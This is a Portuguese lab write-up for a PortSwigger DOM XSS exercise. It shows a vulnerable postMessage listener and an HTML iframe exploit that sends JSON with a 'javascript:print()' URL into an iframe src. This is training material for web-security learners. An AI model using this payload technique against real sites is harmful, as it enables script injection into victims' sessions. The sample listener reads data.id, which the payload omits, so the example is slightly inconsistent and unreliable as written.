# Lab 03 — DOM XSS via Web Messages e JSON.parse

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages-and-json-parse
**Categoria:** DOM-based

## Objetivo

Explorar handler de JSON para injetar URL JavaScript via propriedade de objeto controlada pelo atacante.

## Vulnerabilidade

A página possui um listener que parseia a mensagem como JSON e processa com um switch-case:

```javascript
// Código vulnerável
window.addEventListener('message', function(e) {
  var data = JSON.parse(e.data);
  switch(data.type) {
    case 'load-channel':
      // Atribui data.url ao src de um iframe → vetor de injeção
      document.querySelector('#' + data.id).src = data.url;
      break;
  }
});
```

O atributo `src` de um iframe aceita URLs `javascript:`, que são executadas quando atribuídas.

## Passos para resolver

1. Inspecionar o listener — identificar switch-case com `load-channel`
2. Analisar o sink: confirmar que `url` vai para atributo `src` de iframe
3. Construir JSON com `type` e `url` corretos
4. Hospedar e entregar à vítima

## Exploit / Payload

```html
<html>
  <body>
    <!--
      Enviamos JSON com:
      - type: "load-channel" → ativa o case vulnerável
      - url: "javascript:print()" → executado quando atribuído ao src do iframe
    -->
    <iframe
      src="https://SEU-LAB-ID.web-security-academy.net/"
      onload='this.contentWindow.postMessage("{\"type\":\"load-channel\",\"url\":\"javascript:print()\"}", "*")'>
    </iframe>
  </body>
</html>
```

## Por que funciona

O listener deserializa a mensagem como JSON e usa o campo `type` para selecionar o comportamento. O case `load-channel` atribui o valor de `data.url` diretamente ao atributo `src` de um iframe — que é um sink perigoso para URLs `javascript:`. Quando o navegador processa a atribuição `iframe.src = "javascript:print()"`, interpreta o protocolo `javascript:` e executa o código no contexto da página. O atacante controla completamente o conteúdo da mensagem enviada via `postMessage`, incluindo o campo `url` que chega ao sink sem sanitização.
